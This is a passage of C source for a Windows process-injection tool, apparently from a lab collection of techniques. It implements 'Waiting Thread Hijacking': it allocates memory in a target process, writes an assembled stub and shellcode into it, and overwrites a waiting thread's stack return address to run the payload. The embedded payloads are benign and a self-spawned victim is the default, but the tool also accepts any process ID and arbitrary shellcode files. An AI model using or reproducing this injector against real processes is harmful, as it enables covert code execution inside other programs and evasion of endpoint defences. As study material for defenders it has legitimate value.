                    set_error(last_error, last_error_size,
                              "thread tid %lu not found in pid %lu",
                              (unsigned long)only_tid, (unsigned long)pid);
                } else if (last_error[0] == '\0') {
                    set_error(last_error, last_error_size,
                              "no %s waiting thread with a valid ntdll/kernel32/kernelbase "
                              "return target found in pid %lu",
                              any_reason ? "Waiting" : "Waiting/WrQueue",
                              (unsigned long)pid);
                }
            }
            free(buf);
        }

        if (selected) {
            return TRUE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}

static void emit_bytes(BYTE *buf, size_t *off, const BYTE *bytes, size_t n)
{
    memcpy(buf + *off, bytes, n);
    *off += n;
}

static void put_u32le(BYTE *buf, size_t off, DWORD v)
{
    buf[off + 0] = (BYTE)(v & 0xFF);
    buf[off + 1] = (BYTE)((v >> 8) & 0xFF);
    buf[off + 2] = (BYTE)((v >> 16) & 0xFF);
    buf[off + 3] = (BYTE)((v >> 24) & 0xFF);
}

static void put_u64le(BYTE *buf, size_t off, ULONGLONG v)
{
    int i;
    for (i = 0; i < 8; i++) {
        buf[off + (size_t)i] = (BYTE)((v >> (i * 8)) & 0xFF);
    }
}

/* Build the waiting-thread return stub and append the payload:
 *
 *   [0x00] saved original return address (8 bytes)
 *   [0x10] pushfq; push rax..r15; sub rsp, 0x20
 *          call payload
 *          mov rax, marker_addr; mov dword ptr [rax], WTH_MARKER
 *          add rsp, 0x20; pop r15..rax; popfq
 *          jmp qword ptr [rip + saved_ret_disp]
 *   [..]   payload
 *
 * At stub entry RSP % 16 == 0 (the syscall wrapper's ret popped the stack slot).
 * The 17 pushes leave RSP % 16 == 8; sub rsp, 0x20 keeps it at 8, so the `call`
 * enters the shellcode payload with RSP % 16 == 0. The Mutagen-ICE shellcodes
 * expect a 16-byte-aligned entry stack, then subtract a multiple of 16 before
 * calling WinAPI (giving those callees the standard RSP % 16 == 8 alignment).
 * The 0x20 bytes also provide shadow space for the payload call. The marker
 * write uses RAX (already saved on the stack and restored below) and does not
 * modify RFLAGS. All GPRs and RFLAGS are restored before the final indirect
 * jump. */
static BYTE *build_wth_blob(const BYTE *sc, DWORD sc_size, ULONGLONG orig_ret,
                            ULONGLONG marker_addr,
                            size_t *blob_size_out, size_t *code_size_out,
                            size_t *payload_off_out)
{
    static const BYTE save_seq[] = {
        0x9C,                                           /* pushfq */
        0x50, 0x51, 0x52, 0x53,                         /* push rax, rcx, rdx, rbx */
        0x55, 0x56, 0x57,                               /* push rbp, rsi, rdi */
        0x41, 0x50, 0x41, 0x51, 0x41, 0x52, 0x41, 0x53, /* push r8..r11 */
        0x41, 0x54, 0x41, 0x55, 0x41, 0x56, 0x41, 0x57, /* push r12..r15 */
        0x48, 0x83, 0xEC, 0x20                          /* sub rsp, 0x20 */
    };
    static const BYTE marker_seq_prefix[] = {
        0x48, 0xB8,                                     /* mov rax, imm64 */
    };
    static const BYTE marker_store[] = {
        0xC7, 0x00                                      /* mov dword [rax], imm32 */
    };
    static const BYTE after_call[] = {
        0x48, 0x83, 0xC4, 0x20,                         /* add rsp, 0x20 */
        0x41, 0x5F, 0x41, 0x5E, 0x41, 0x5D, 0x41, 0x5C, /* pop r15..r12 */
        0x41, 0x5B, 0x41, 0x5A, 0x41, 0x59, 0x41, 0x58, /* pop r11..r8 */
        0x5F, 0x5E, 0x5D, 0x5B, 0x5A, 0x59, 0x58,       /* pop rdi..rax */
        0x9D                                            /* popfq */
    };
    size_t alloc = WTH_CODE_OFF + 256 + 16 + (size_t)sc_size;
    BYTE *blob = (BYTE *)calloc(1, alloc);
    size_t off = WTH_CODE_OFF;
    size_t call_disp_off;
    size_t call_end;
    size_t jmp_disp_off;
    size_t payload_off;
    long long rel;

    if (!blob) {
        return NULL;
    }

    put_u64le(blob, WTH_RET_SLOT_OFF, orig_ret);

    emit_bytes(blob, &off, save_seq, sizeof(save_seq));

    blob[off++] = 0xE8; /* call rel32 */
    call_disp_off = off;
    off += 4;
    call_end = off;

    emit_bytes(blob, &off, marker_seq_prefix, sizeof(marker_seq_prefix));
    put_u64le(blob, off, marker_addr);
    off += 8;
    emit_bytes(blob, &off, marker_store, sizeof(marker_store));
    put_u32le(blob, off, WTH_MARKER);
    off += 4;

    emit_bytes(blob, &off, after_call, sizeof(after_call));

    /* jmp qword ptr [rip + disp32] -> saved original return address */
    blob[off++] = 0xFF;
    blob[off++] = 0x25;
    jmp_disp_off = off;
    off += 4;
    put_u32le(blob, jmp_disp_off,
              (DWORD)((long long)WTH_RET_SLOT_OFF - (long long)off));

    payload_off = (off + 15u) & ~(size_t)15u;
    if (payload_off + (size_t)sc_size > alloc) {
        free(blob);
        return NULL;
    }
    rel = (long long)payload_off - (long long)call_end;
    put_u32le(blob, call_disp_off, (DWORD)rel);

    memcpy(blob + payload_off, sc, (size_t)sc_size);

    *blob_size_out = payload_off + (size_t)sc_size;
    if (code_size_out) {
        *code_size_out = off - WTH_CODE_OFF;
    }
    if (payload_off_out) {
        *payload_off_out = payload_off;
    }
    return blob;
}

static BOOL try_open_wake_event(DWORD pid, int is_spawned, HANDLE *event_out)
{
    WCHAR name[128];
    int attempts = is_spawned ? 25 : 1;
    int i;

    *event_out = NULL;
    swprintf(name, sizeof(name) / sizeof(name[0]),
             EVENT_WAKE_FMT, (unsigned long)pid);
    for (i = 0; i < attempts; i++) {
        HANDLE h = OpenEventW(EVENT_MODIFY_STATE, FALSE, name);
        if (h) {
            *event_out = h;
            return TRUE;
        }
        if (i + 1 < attempts) {
            Sleep(20);
        }
    }
    return FALSE;
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

int main(int argc, char **argv)
{
    DWORD target_pid    = 0;
    DWORD target_tid    = 0;
    DWORD victim_wait   = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms    = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    int use_rwx = 0;
    int keep_victim = 0;
    int victim_arg = 0;
    int any_reason = 0;
    VictimMode victim_mode = VICTIM_MODE_QUEUE;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    HANDLE h_wake = NULL;
    ModuleList modules;
    WaitCandidate cand;
    char select_err[320];

    BYTE *blob = NULL;
    size_t blob_size = 0;
    size_t code_size = 0;
    size_t payload_off = 0;
    LPVOID remote_buf = NULL;
    LPVOID remote_marker = NULL;
    SIZE_T written = 0;
    DWORD old_protect = 0;
    ULONGLONG stub_entry = 0;
    ULONGLONG marker_addr = 0;

    int ret_patched = 0;
    int marker_seen = 0;
    int process_exited = 0;
    int exited_unexpected = 0;
    DWORD process_code = 0;
    int safe_to_free = 0;
    int rc = 1;
    int i;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&modules, sizeof(modules));
    ZeroMemory(&cand, sizeof(cand));
    select_err[0] = '\0';

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "queue") == 0) {
                victim_mode = VICTIM_MODE_QUEUE;
            } else {
                fprintf(stderr, "[-] unknown victim mode '%s' (try queue)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--thread-id") == 0 && i + 1 < argc) {
            target_tid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--wait-reason") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "queue") == 0) {
                any_reason = 0;
            } else if (strcmp(m, "any") == 0) {
                any_reason = 1;
            } else {
                fprintf(stderr, "[-] unknown wait reason '%s' (try queue, any)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--rwx") == 0) {
            use_rwx = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    load_dynamic_apis();

    if (victim_arg) {
        return run_victim(victim_wait, victim_mode);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 6: Waiting Thread Hijacking (stack return overwrite via "
           "SystemProcessInformation + GetThreadContext + ReadProcessMemory/WriteProcessMemory)\n");
    printf("[*] required precondition: target has a waiting thread (default WrQueue) whose "
           "[RSP] return address is inside ntdll/kernel32/kernelbase; thread opened with "
           "THREAD_GET_CONTEXT only; no SuspendThread/SetThreadContext/APC; waiting thread "
           "must wake on its own after the return address is overwritten\n");

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    if (target_pid != 0 && result_check && strcmp(result_check, "exit_error") == 0) {
        fprintf(stderr, "[-] refusing to inject exit_error into existing --pid %lu; "
                        "exit_error is only allowed on a self-spawned victim\n",
                (unsigned long)target_pid);
        if (sc_owned) free((void *)sc);
        return 2;
    }

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=%ls\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId,
               victim_mode_name(victim_mode));
        printf("[*] lab victim precondition: --victim-mode queue creates a worker thread "
               "blocked in GetQueuedCompletionStatus/NtRemoveIoCompletion (WrQueue) and a "
               "named wake event (test harness only, not a generic real target)\n");
        Sleep(150); /* let the victim loader/worker settle into the wait */
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu; target must already have a suitable waiting thread "
               "(select with --thread-id TID, --wait-reason queue|any)\n",
               (unsigned long)target_pid);
        printf("[*] required access: PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|"
               "PROCESS_QUERY_INFORMATION|SYNCHRONIZE, plus THREAD_GET_CONTEXT on the target thread\n");
    }

    /* Warm up wake event first for spawned victims so the victim has created it. */
    if (try_open_wake_event(target_pid, spawned, &h_wake)) {
        printf("[+] lab wake event found: Local\\procinj-wth-wake-%lu (will be signaled after patch)\n",
               (unsigned long)target_pid);
    } else {
        printf("[*] no lab wake event Local\\procinj-wth-wake-%lu; relying on the target thread "
               "to wake naturally after patch\n", (unsigned long)target_pid);
    }

    /* 1. OpenProcess (no PROCESS_CREATE_THREAD). */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* 2. Load target modules for return-target validation. */
    if (!load_target_modules(target_pid, &modules)) {
        fprintf(stderr, "[-] failed to enumerate modules for pid %lu\n",
                (unsigned long)target_pid);
        goto cleanup;
    }
    printf("[+] target modules enumerated: %d (return target allowed in ntdll/kernel32/kernelbase)\n",
           modules.count);

    /* 3. Enumerate processes/threads and find a waiting WrQueue thread. */
    if (!select_waiting_thread(target_pid, h_proc, &modules, target_tid,
                               any_reason, spawned ? 1500 : 750, &cand,
                               select_err, sizeof(select_err))) {
        if (target_tid != 0) {
            fprintf(stderr, "[-] precondition not met for explicit thread tid=%lu: %s\n",
                    (unsigned long)target_tid, select_err[0] ? select_err : "not usable");
        } else {
            fprintf(stderr, "[-] precondition not met: %s\n",
                    select_err[0] ? select_err : "no suitable waiting thread found");
        }
        printf("[*] a suitable target must already have a thread in Waiting state (default "
               "WaitReason=WrQueue) whose [RSP] points to a return address in "
               "ntdll.dll/kernel32.dll/kernelbase.dll\n");
        goto cleanup;
    }

    printf("[+] target thread: tid=%lu state=%lu/%s wait_reason=%lu/%s start=0x%p\n",
           (unsigned long)cand.tid, (unsigned long)cand.thread_state,
           thread_state_name(cand.thread_state), (unsigned long)cand.wait_reason,
           wait_reason_name(cand.wait_reason),
           (void *)(ULONG_PTR)cand.start_address);
    printf("[+] GetThreadContext: RSP=0x%p (waiting syscall wrapper top of stack)\n",
           (void *)(ULONG_PTR)cand.rsp);
    {
        char mod_name[128];
        wide_to_narrow(cand.ret_module_name, mod_name, sizeof(mod_name));
        printf("[+] ReadProcessMemory([RSP]): ret=0x%p -> %s+0x%llx (validated)\n",
               (void *)(ULONG_PTR)cand.ret, mod_name,
               (unsigned long long)cand.ret_module_offset);
    }
    printf("[+] OpenThread(THREAD_GET_CONTEXT) on tid=%lu: success (no THREAD_SET_CONTEXT, "
           "no THREAD_SUSPEND_RESUME)\n", (unsigned long)cand.tid);

    /* 4. Allocate a separate RW marker page (so the stub blob can be RX) and
     * stage the stub+payload blob containing the original return. */
    remote_marker = VirtualAllocEx(h_proc, NULL, 0x1000,
                                   MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_marker) {
        fprintf(stderr, "[-] VirtualAllocEx(marker) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    marker_addr = (ULONGLONG)(ULONG_PTR)remote_marker;
    printf("[+] VirtualAllocEx marker: 0x%p (4096 bytes, RW)\n", remote_marker);

    blob = build_wth_blob(sc, sc_size, cand.ret, marker_addr,
                          &blob_size, &code_size, &payload_off);
    if (!blob) {
        fprintf(stderr, "[-] failed to build waiting-thread hijack blob\n");
        goto cleanup;
    }

    remote_buf = VirtualAllocEx(h_proc, NULL, blob_size,
                                MEM_COMMIT | MEM_RESERVE,
                                use_rwx ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE);
    if (!remote_buf) {
        fprintf(stderr, "[-] VirtualAllocEx failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    printf("[+] VirtualAllocEx: 0x%p (%lu bytes, %s)\n", remote_buf,
           (unsigned long)blob_size, use_rwx ? "RWX" : "RW");

    if (!WriteProcessMemory(h_proc, remote_buf, blob, blob_size, &written) ||
        written != blob_size) {
        fprintf(stderr, "[-] WriteProcessMemory(blob) failed (error %lu, wrote %lu/%lu)\n",
                GetLastError(), (unsigned long)written, (unsigned long)blob_size);
        goto cleanup;
    }
    stub_entry = (ULONGLONG)(ULONG_PTR)remote_buf + WTH_CODE_OFF;
    printf("[+] blob written: %lu/%lu bytes; saved_ret@+0x%x=0x%p marker=0x%p "
           "code@+0x%x (%lu bytes) payload@+0x%x (%lu bytes)\n",
           (unsigned long)written, (unsigned long)blob_size,
           WTH_RET_SLOT_OFF, (void *)(ULONG_PTR)cand.ret,
           (void *)(ULONG_PTR)marker_addr,
           WTH_CODE_OFF, (unsigned long)code_size,
           (unsigned)payload_off, (unsigned long)sc_size);

    if (!use_rwx) {
        if (!VirtualProtectEx(h_proc, remote_buf, blob_size,
                              PAGE_EXECUTE_READ, &old_protect)) {
            fprintf(stderr, "[-] VirtualProtectEx failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        printf("[+] VirtualProtectEx: RW -> RX\n");
    }

    /* 5. Verify stack slot still holds the original return, then overwrite it. */
    {
        ULONGLONG current = 0;
        SIZE_T rd = 0;
        if (!ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)cand.rsp,
                               &current, sizeof(current), &rd) ||
            rd != sizeof(current)) {
            fprintf(stderr, "[-] re-read stack return slot 0x%p failed (error %lu)\n",
                    (void *)(ULONG_PTR)cand.rsp, GetLastError());
            goto cleanup;
        }
        if (current != cand.ret) {
            fprintf(stderr, "[-] stack slot 0x%p changed before patch: expected 0x%p, found 0x%p "
                            "(waiting thread woke); aborting without patching\n",
                    (void *)(ULONG_PTR)cand.rsp, (void *)(ULONG_PTR)cand.ret,
                    (void *)(ULONG_PTR)current);
            goto cleanup;
        }
    }

    if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)cand.rsp,
                            &stub_entry, sizeof(stub_entry), &written) ||
        written != sizeof(stub_entry)) {
        fprintf(stderr, "[-] WriteProcessMemory(stack return slot 0x%p) failed "
                        "(error %lu, wrote %lu/%lu)\n",
                (void *)(ULONG_PTR)cand.rsp, GetLastError(),
                (unsigned long)written, (unsigned long)sizeof(stub_entry));
        goto cleanup;
    }
    ret_patched = 1;
    printf("[+] WriteProcessMemory stack return slot 0x%p: 0x%p -> 0x%p (stub entry = blob+0x%x)\n",
           (void *)(ULONG_PTR)cand.rsp, (void *)(ULONG_PTR)cand.ret,
           (void *)(ULONG_PTR)stub_entry, WTH_CODE_OFF);

    /* 6. For the lab victim, signal the named event so its worker returns from the wait. */
    if (h_wake) {
        if (!SetEvent(h_wake)) {
            fprintf(stderr, "[-] SetEvent(lab wake event) failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        printf("[+] SetEvent lab wake event: worker will return from GetQueuedCompletionStatus "
               "and follow the replaced return address\n");
    }

    /* 7. Poll for completion marker or process exit. */
    {
        ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;
        for (;;) {
            DWORD marker = 0;
            SIZE_T rd = 0;
            if (ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)marker_addr,
                                  &marker, sizeof(marker), &rd) &&
                rd == sizeof(marker) && marker == WTH_MARKER) {
                marker_seen = 1;
                break;
            }
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                break;
            }
            if (GetTickCount64() >= deadline) {
                break;
            }
            Sleep(10);
        }
    }

    if (marker_seen) {
        printf("[+] restore path ran: completion marker 0x%08lx written at 0x%p; "
               "stub restored GPRs/RFLAGS and jumped to original ret\n",
               (unsigned long)WTH_MARKER, (void *)(ULONG_PTR)marker_addr);
        Sleep(RESTORE_SETTLE_MS);
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            exited_unexpected = 1;
            printf("[-] target exited after marker (exit code=%lu)\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target still running after restore settle window (%lu ms)\n",
                   (unsigned long)RESTORE_SETTLE_MS);
        }
        safe_to_free = !exited_unexpected;
    } else if (process_exited) {
        printf("[+] target process exited during trigger wait, exit code=%lu\n",
               (unsigned long)process_code);
        if (result_check && strcmp(result_check, "exit_error") == 0) {
            safe_to_free = 1;
        } else {
            exited_unexpected = 1;
            safe_to_free = 1;
        }
    } else {
        SIZE_T rd = 0;
        ULONGLONG current = 0;

        fprintf(stderr, "[-] timeout after %lu ms: completion marker not observed\n",
                (unsigned long)timeout_ms);
        /* Try to restore the original return slot so a still-waiting thread is
         * not redirected if it wakes later. */
        if (ret_patched &&
            ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)cand.rsp,
                              &current, sizeof(current), &rd) &&
            rd == sizeof(current)) {
            if (current == stub_entry) {
                if (WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)cand.rsp,
                                       &cand.ret, sizeof(cand.ret), &written) &&
                    written == sizeof(cand.ret)) {
                    printf("[*] timeout cleanup: restored stack return slot 0x%p to original 0x%p\n",
                           (void *)(ULONG_PTR)cand.rsp, (void *)(ULONG_PTR)cand.ret);
                } else {
                    fprintf(stderr, "[-] timeout cleanup: failed to restore stack return slot "
                                    "(error %lu)\n", GetLastError());
                }
            } else if (current == cand.ret) {
                printf("[*] timeout cleanup: stack return slot 0x%p already holds original 0x%p\n",
                       (void *)(ULONG_PTR)cand.rsp, (void *)(ULONG_PTR)cand.ret);
            } else {
                fprintf(stderr, "[-] timeout cleanup: stack return slot 0x%p changed to 0x%p "
                                "(expected stub 0x%p); not overwriting\n",
                        (void *)(ULONG_PTR)cand.rsp, (void *)(ULONG_PTR)current,
                        (void *)(ULONG_PTR)stub_entry);
            }
        }
        /* Thread may already have popped the return address, so leave the remote
         * buffer allocated for a live external target. */
        safe_to_free = 0;
        if (spawned && !keep_victim) {
            printf("[*] spawned victim will be terminated, which releases the remote buffer\n");
        }
    }

    /* 8. Verify payload side effects. */
    if (exited_unexpected) {
        fprintf(stderr, "[-] target exited unexpectedly after hijack; injection not verified\n");
        goto cleanup;
    }
    if (result_check && strcmp(result_check, "exit_error") == 0) {
        if (!process_exited || process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %s%lu\n",
                    process_exited ? "exit code " : "still running, code ",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode with exit code 42 "
               "(exit_error does not return, so no marker expected)\n");
        rc = 0;
    } else if (marker_seen) {
        if (result_check && strcmp(result_check, "create_temp_file") == 0) {
            WCHAR path[MAX_PATH + 64];
            if (build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid) &&
                GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
                char path_ascii[MAX_PATH + 128];
                wide_to_narrow(path, path_ascii, sizeof(path_ascii));
                printf("[+] verified temp file created: %s\n", path_ascii);
                rc = 0;
            } else {
                fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                        (unsigned long)target_pid);
                goto cleanup;
            }
        } else if (result_check && strcmp(result_check, "print_message") == 0) {
            if (spawned) {
                printf("[+] print_message executed (output appears on inherited stdout)\n");
            } else {
                printf("[*] print_message executed on existing --pid target; delivery is not "
                       "remotely verifiable (use create_temp_file to verify)\n");
            }
            rc = 0;
        } else {
            printf("[+] shellcode executed and returned through the waiting-thread stub\n");
            rc = 0;
        }
    } else if (process_exited && result_check && strcmp(result_check, "exit_error") == 0) {
        /* handled above */
    } else {
        fprintf(stderr, "[-] injection not verified: no completion marker and no expected exit\n");
        goto cleanup;
    }

cleanup:
    if (h_proc && (remote_buf || remote_marker) && !process_exited) {
        if (safe_to_free) {
            if (remote_buf && !VirtualFreeEx(h_proc, remote_buf, 0, MEM_RELEASE)) {
                fprintf(stderr, "[-] cleanup: VirtualFreeEx(blob) failed (error %lu)\n",
                        GetLastError());
            }
            if (remote_marker && !VirtualFreeEx(h_proc, remote_marker, 0, MEM_RELEASE)) {
                fprintf(stderr, "[-] cleanup: VirtualFreeEx(marker) failed (error %lu)\n",
                        GetLastError());
            }
            printf("[+] cleanup: remote blob/marker allocations freed\n");
        } else {
            printf("[*] cleanup: leaving remote blob 0x%p / marker 0x%p in target "
                   "(thread may still reference the stub)\n",
                   remote_buf, remote_marker);
        }
    }

    if (cand.h_thread) CloseHandle(cand.h_thread);
    if (h_wake)       CloseHandle(h_wake);
    if (h_proc)       CloseHandle(h_proc);
    free_module_list(&modules);
    free(blob);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            printf("[*] cleanup: terminating spawned victim pid=%lu\n",
                   (unsigned long)target_pid);
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (!spawned) {
        printf("[*] cleanup: handles closed; existing target left running\n");
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
